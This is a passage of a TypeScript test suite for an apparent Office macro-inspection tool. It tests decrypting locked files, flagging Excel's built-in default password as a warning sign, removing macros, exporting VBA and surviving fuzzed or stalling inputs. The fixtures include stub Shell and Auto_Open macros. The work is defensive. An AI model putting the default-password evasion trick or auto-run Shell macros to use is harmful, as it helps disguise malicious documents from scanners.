		key = sha(key, u32(0));
		const own = sha(Uint8Array.from({ length: 64 }, (_, i) => 0x36 ^ (key[i] ?? 0))).subarray(0, 16);
		const cipher = (bytes: Uint8Array) => {
			const aes = createCipheriv('aes-128-ecb', own, null).setAutoPadding(false);
			return new Uint8Array(Buffer.concat([aes.update(Buffer.concat([bytes, new Uint8Array(-bytes.length & 15)])), aes.final()]));
		};
		const check = Uint8Array.from({ length: 16 }, (_, i) => 200 - i);
		const info = Buffer.concat([Uint8Array.from([3, 0, 2, 0]), u32(0x24, 32, 0x24, 0, 0x660e, 0x8004, 128, 24, 0, 0), u32(16), salt, cipher(check), u32(20), cipher(sha(check))]);
		return compound({ EncryptionInfo: new Uint8Array(info), EncryptedPackage: new Uint8Array(Buffer.concat([u32(data.length, 0), cipher(data)])) });
	}

	it('with the right password only', async () => {
		expect(await openOfficeFile(file('a.xlsx', locked()))).toEqual({ asks: 'password', wrong: false });
		expect(await openOfficeFile(file('a.xlsx', locked()), 'Tiffin')).toEqual({ asks: 'password', wrong: true });
		expect(await open('a.xlsx', locked(), 'tiffin')).toMatchObject({ program: 'excel', modules: [], lockedWith: 'password' });
	});

	it('and with the one that Excel has for everybody, which is a sign', async () => {
		const sample = new Uint8Array(await (await sampleFile()).arrayBuffer());
		const office = await open('a.xlsm', await lock(sample, ['Velvet', 'Sweatshop'].join('')));
		expect(office.lockedWith).toBe('excel');
		expect(office.modules).toHaveLength(3);
		expect(meaningOf(office).signs.map(({ id }) => id)).toContain('built-in');
		expect(new Uint8Array(await office.blob.arrayBuffer())).toEqual(sample);
		expect(await openOfficeFile(file('a.xlsm', await lock(sample, 'else')))).toEqual({ asks: 'password', wrong: false });
	});
});

describe('makes a copy without macros', () => {
	it('with everything else as it was', async () => {
		const source = await sampleFile();
		const office = await open('list.xlsm', source);
		const { blob, name, left, signed } = await withoutMacros(office, 'list.xlsm');
		expect({ name, left, signed }).toEqual({ name: 'list-without-macros.xlsx', left: [], signed: false });
		const [before, after] = [unzipSync(new Uint8Array(await source.arrayBuffer())), unzipSync(new Uint8Array(await blob.arrayBuffer()))];
		expect(Object.keys(after)).toEqual(['[Content_Types].xml', '_rels/.rels', 'xl/workbook.xml', 'xl/_rels/workbook.xml.rels', 'xl/worksheets/sheet1.xml']);
		for (const part of ['_rels/.rels', 'xl/worksheets/sheet1.xml']) expect(after[part]).toEqual(before[part]);
		const text = (part: string) => new TextDecoder().decode(after[part]);
		expect(text('[Content_Types].xml')).not.toMatch(/macro|vba/i);
		expect(text('xl/workbook.xml')).toMatch(/<sheets><sheet name="Prices" sheetId="1" r:id="rId1"\/><\/sheets><\/workbook>$/);
		const again = await open(name, blob);
		expect(meaningOf(again)).toEqual({ starts: [], can: [], hidden: [], copies: [], hosts: [], signs: [] });
	});

	it('where names and views still mean the same sheets', () => {
		const sheets = ['<sheet name="M" r:id="m"/>', '<sheet name="A" state="hidden" r:id="a"/>', '<sheet name="N &amp; O" r:id="n"/>', '<sheet name="B" state="hidden" r:id="b"/>'].join('');
		const names = ['<definedName name="_xlnm.Print_Area" localSheetId="3">B!$A$1</definedName>', '<definedName name="x" localSheetId="0">1</definedName>', '<definedName name="y">\'N &amp; O\'!$A$1</definedName>', '<definedName name="z">A!$M$1</definedName>'].join('');
		const { xml, names: gone } = withoutSheets(`<workbook><bookViews><workbookView firstSheet="2" activeTab="3"/></bookViews><sheets>${sheets}</sheets><definedNames>${names}</definedNames></workbook>`, new Set(['m', 'n']));
		expect(gone).toEqual(['M', 'N & O']);
		// One sheet has to be shown, or Excel doesn't open it.
		expect(xml).toBe('<workbook><bookViews><workbookView firstSheet="0" activeTab="1"/></bookViews><sheets><sheet name="A" r:id="a"/><sheet name="B" state="hidden" r:id="b"/></sheets><definedNames><definedName name="_xlnm.Print_Area" localSheetId="1">B!$A$1</definedName><definedName name="z">A!$M$1</definedName></definedNames></workbook>');
		expect(() => withoutSheets('<workbook><sheets><sheet name="M" r:id="m"/></sheets></workbook>', new Set(['m']))).toThrow('nothing but macros');
	});

	it('unless the macros are part of a binary workbook, or the file is too old', async () => {
		const office = await open('a.xlsb', binarySheets());
		await expect(withoutMacros(office, 'a.xlsb')).rejects.toThrow('No copy without macros');
		expect(canClean(await open('a.xls', oldSheets()))).toBe(false);
	});
});

it('saves the code as files that Office can import', async () => {
	const { modules } = await open('a.xlsm', await sampleFile());
	const { name, blob } = codeFile(modules, 'a');
	const files = unzipSync(new Uint8Array(await blob.arrayBuffer()));
	expect([name, ...Object.keys(files)]).toEqual(['a-macros.zip', 'ThisWorkbook.cls', 'Prices.bas', 'Data.txt']);
	expect(new TextDecoder().decode(files['Prices.bas'])).toMatch(/^Attribute VB_Name = "Prices"\r\n' Invented[\s\S]+\r\nEnd Function\r\n$/);
	expect(codeFile([{ name: 'A/B', kind: 'module', code: 'x' }], 'a').name).toBe('A_B.bas');
});

it('colours code without changing it', () => {
	const code = 'If a = "Then" Then Exit Sub \' If\n\tx = 1.5: Y = [A1] _\n\t& "b"\nRem As\nEnd If';
	const lines = paint(code);
	expect(lines.map((line) => line.map(({ text }) => text).join('')).join('\n')).toBe(code);
	expect(lines[0]!.filter(({ kind }) => kind)).toEqual([{ kind: 'key', text: 'If' }, { kind: 'text', text: '"Then"' }, { kind: 'key', text: 'Then' }, { kind: 'key', text: 'Exit' }, { kind: 'key', text: 'Sub' }, { kind: 'note', text: "' If" }]);
	expect(lines[3]).toEqual([{ kind: 'note', text: 'Rem As' }]);
});

it('survives damaged files and says what’s wrong', async () => {
	await expect(openOfficeFile(file('a.docm', new Uint8Array()))).rejects.toThrow('is empty');
	await expect(openOfficeFile(file('a.docm', encode('Hello')))).rejects.toThrow('isn’t a Word, Excel or PowerPoint file');
	for (const other of ['{\\rtf1\\ansi x}', 'MIME-Version: 1.0\r\n', '<html xmlns:o="x">', '<?xml version="1.0"?><?mso-application progid="Word.Document"?>', 'ID;PWXL;N;E', '\x09\x04\x06\0\0\0\x10\0'])
		await expect(openOfficeFile(file('invoice.doc', encode(other))), other).rejects.toThrow('“invoice.doc” is another kind of file, such as RTF or a web page. It can’t be checked here.');
	const files = [new Uint8Array(await (await sampleFile()).arrayBuffer()), oldSheets(), binarySheets(), await compound(projectStreams([{ name: 'A', code: 'Sub A()\nShell "x"\nEnd Sub' }])), locked()];
	let seed = 7;
	const random = (n: number) => (seed = (seed * 48271) % 0x7fffffff) % n;
	for (const source of files)
		for (let n = 0; n < 60; n++) {
			const bytes = new Uint8Array(source);
			if (n % 4 === 3) bytes.fill(random(256), random(bytes.length), random(bytes.length));
			else for (let i = 0; i <= n % 8; i++) bytes[random(bytes.length)] = random(256);
			const office = await openOfficeFile(file('a.xlsm', n % 10 === 9 ? bytes.subarray(0, random(bytes.length)) : bytes)).catch((error: unknown) => {
				if (!(error instanceof ToolError)) throw error;
			});
			if (!office || 'asks' in office) continue;
			meaningOf(office);
			if (canClean(office)) await withoutMacros(office, 'a.xlsm').catch((error: unknown) => {
				if (!(error instanceof ToolError)) throw error;
			});
		}
}, 60_000);

it('doesn’t take long for code that’s written to keep it busy', async () => {
	const began = performance.now();
	expect(about('x = __proto__(1)\ny = constructor("a")').signs).toEqual([]);
	for (const signs of ['-'.repeat(20_000), 'not '.repeat(20_000), '2 ^ '.repeat(20_000)]) expect(about(`x = ${signs}1`).signs.map(({ id }) => id)).toEqual(['unseen']);
	for (const words of ['QUOTE 1'.padEnd(46, '1') + 'x', 'QUOTE ' + '1 '.repeat(5000) + 'x', `QUOTE ${'"a'.repeat(5000)}`, ' \\* a'.repeat(5000)]) fieldsIn(`\x13${words}\x15`);
	for (const xml of ['<Relationship '.repeat(50_000), `<Relationship ${'a'.repeat(200_000)}`, `<Relationship Target="${' '.repeat(200_000)}`, '<!--'.repeat(50_000), '<Relationship Id="1"/>'.repeat(20_000)]) relations(xml);
	await open('a.xlsm', await workbook({ name: 'A', code: `x = 1${' '.repeat(100_000)}\ny` }));
	for (const code of ['Sub A\n'.repeat(40_000), `Sub Auto_Open()\n${'A\n'.repeat(20_000)}End Sub\n${'Sub A()\nA\nEnd Sub\n'.repeat(20_000)}`]) about(code);
	for (const code of [`x = ${'('.repeat(100_000)}`, `x = ${'"a" & '.repeat(100_000)}"b"`, 's = s & "abcdefgh"\n'.repeat(30_000), `x = Array(${'1,'.repeat(200_000)}1)`, '"'.repeat(200_000), ' _\n'.repeat(100_000), `x = "${'QUJD'.repeat(50_000)}"`, `Sub A()\n${'A: A\n'.repeat(50_000)}End Sub`]) about(code);
	expect(performance.now() - began).toBeLessThan(20_000);
}, 60_000);
